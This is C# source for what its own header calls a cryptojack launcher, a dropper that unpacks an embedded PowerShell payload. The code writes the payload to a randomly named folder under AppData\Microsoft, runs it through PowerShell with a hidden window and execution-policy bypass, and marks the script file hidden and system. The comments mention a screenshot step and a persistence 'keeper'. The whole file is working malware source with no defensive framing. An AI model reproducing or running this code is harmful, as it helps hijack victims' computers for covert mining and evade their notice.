// Cryptojack launcher - compiles to a single executable with csc.exe
// The payload is DEFLATE-compressed and attached as a managed resource, so the
// generated C# source stays tiny (csc chokes past ~16k of string literals with
// "No logical space left to create more user strings").
using System;
using System.IO;
using System.IO.Compression;
using System.Text;
using System.Diagnostics;
using System.Reflection;

class Launcher
{
    static string Rand(int n)
    {
        var sb = new StringBuilder();
        var r = new Random(Guid.NewGuid().GetHashCode());
        const string cs = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        for (int i = 0; i < n; i++) sb.Append(cs[r.Next(cs.Length)]);
        return sb.ToString();
    }

    static byte[] LoadPayload()
    {
        var asm = Assembly.GetExecutingAssembly();
        string name = null;
        foreach (var s in asm.GetManifestResourceNames())
            if (s.IndexOf("payload.bin", StringComparison.OrdinalIgnoreCase) >= 0) { name = s; break; }
        if (name == null) return null;
        using (var raw = asm.GetManifestResourceStream(name))
        using (var ms = new MemoryStream())
        {
            if (name.EndsWith(".gz"))
            {
                using (var gz = new DeflateStream(raw, CompressionMode.Decompress))
                    gz.CopyTo(ms);
            }
            else { raw.CopyTo(ms); }
            return ms.ToArray();
        }
    }

    static void Main(string[] args)
    {
        try
        {
            var bytes = LoadPayload();
            if (bytes == null || bytes.Length == 0) { Environment.Exit(1); }

            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                                      "Microsoft", Rand(10));
            Directory.CreateDirectory(dir);
            string ps1 = Path.Combine(dir, Rand(7) + ".ps1");
            File.WriteAllText(ps1, Encoding.UTF8.GetString(bytes), Encoding.UTF8);

            string ps = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                                     "System32\\WindowsPowerShell\\v1.0\\powershell.exe");
            var psi = new ProcessStartInfo(ps);
            psi.Arguments = "-w hidden -nop -ep bypass -f \"" + ps1 + "\" -Mode install";
            // The EXE exits immediately after spawning. Without a breakaway the child sits
// in the caller's job object and is killed mid-install when the parent dies.
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            try
            {
                // own handles: the child must not depend on the EXE's stdio
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
            }
            catch { }
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            var child = Process.Start(psi);
            // drain the pipes, otherwise a full buffer blocks the child forever
            try
            {
                child.OutputDataReceived += (a, b) => { };
                child.ErrorDataReceived += (a, b) => { };
                child.BeginOutputReadLine();
                child.BeginErrorReadLine();
            }
            catch { }
            try { File.SetAttributes(ps1, FileAttributes.Hidden | FileAttributes.System); } catch {}
            // A fixed sleep is fragile: the install tails off with a screenshot and
            // the keeper spawn, which can take 30s+. Wait for the child to finish,
            // capped so a hung child cannot pin the EXE open forever.
            try { child.WaitForExit(120000); } catch { System.Threading.Thread.Sleep(15000); }
        }
        catch {}
        Environment.Exit(0);
    }
}
